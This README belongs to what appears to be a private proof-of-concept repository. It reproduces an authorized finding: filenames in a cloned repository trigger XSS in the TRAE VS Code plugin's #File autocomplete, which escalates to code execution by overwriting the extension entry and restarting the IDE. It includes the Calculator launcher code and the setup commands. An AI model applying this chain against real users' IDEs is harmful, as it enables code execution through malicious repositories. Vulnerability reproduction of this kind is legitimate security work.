# TRAE GitHub Filename WebView XSS Calculator PoC

This private test repository contains POSIX filenames used to reproduce the
authorized TRAE VS Code plugin 1.7.3 `#File` autocomplete issue on macOS/Linux.

Do not publish this repository publicly. Use an isolated VS Code profile,
isolated extension directory, and a copied plugin installation.

## Why GitHub Can Carry the Trigger

Git stores path names as bytes except for `/` and NUL. A file committed from
macOS/Linux can therefore contain `<`, `>`, quotes, and HTML event-handler text.
GitHub's website may escape the display, but cloning the repository on a POSIX
filesystem restores the original filename.

The GitHub URL is only the delivery step. The confirmed trigger still requires
the tester to clone/open the repository, open TRAE Chat, and enter the matching
`#File` prefix. The result executes when it appears; selecting the result is not
required.

## Included Prefixes

- `#File:proof`: displays `TRAE_XSS_EXECUTED` in the Chat WebView.
- `#File:w2`: writes `TRAE_GITHUB_WRITE_OK` to `/tmp/trae_github_write_canary`.
- `#File:rcecalc`: writes a Calculator launcher to `/tmp/p`, overwrites the
  isolated entry exposed at `/tmp/ext`, waits, and calls `restartIDE`.

## Prepare an Isolated Target

1. Copy the TRAE plugin into an isolated VS Code `--extensions-dir`.
2. Back up the copied `dist/extension.js` and record its SHA-256.
3. Point `/tmp/ext` at the copied entry, never the normal user installation:

```bash
rm -f /tmp/ext /tmp/p
ln -s "/absolute/path/to/isolated/marscode.marscode-extension-1.7.3/dist/extension.js" /tmp/ext
```

4. Start VS Code with isolated `--user-data-dir` and `--extensions-dir` values.
5. Open this cloned repository and trigger `#File:rcecalc` in TRAE Chat.
6. After the IDE reloads, macOS Calculator should open.

The Calculator launcher is:

```javascript
require("child_process").exec("open -a Calculator")
exports.activate = () => 0
```

## Create and Upload the GitHub Repository

The generated trigger files are already present and committed locally. Create
an empty **private** repository on GitHub, then run:

```bash
git remote add origin git@github.com:<account>/<private-repository>.git
git push -u origin main
```

Alternatively, with GitHub CLI:

```bash
gh repo create <account>/<private-repository> \
  --private \
  --source=. \
  --remote=origin \
  --push
```

Do not recreate the trigger files through GitHub's web editor. Commit and push
them from macOS/Linux so the original path bytes are preserved.

## Verify the Commit

```bash
git -c core.quotePath=false ls-tree -r --name-only HEAD
```

All generated filenames must be below the common 255-byte component limit.

## Cleanup

```bash
rm -f /tmp/ext /tmp/p /tmp/trae_github_write_canary
```

Restore the isolated `dist/extension.js` from its backup, verify the original
SHA-256, restart the isolated VS Code instance, and remove the isolated profile.

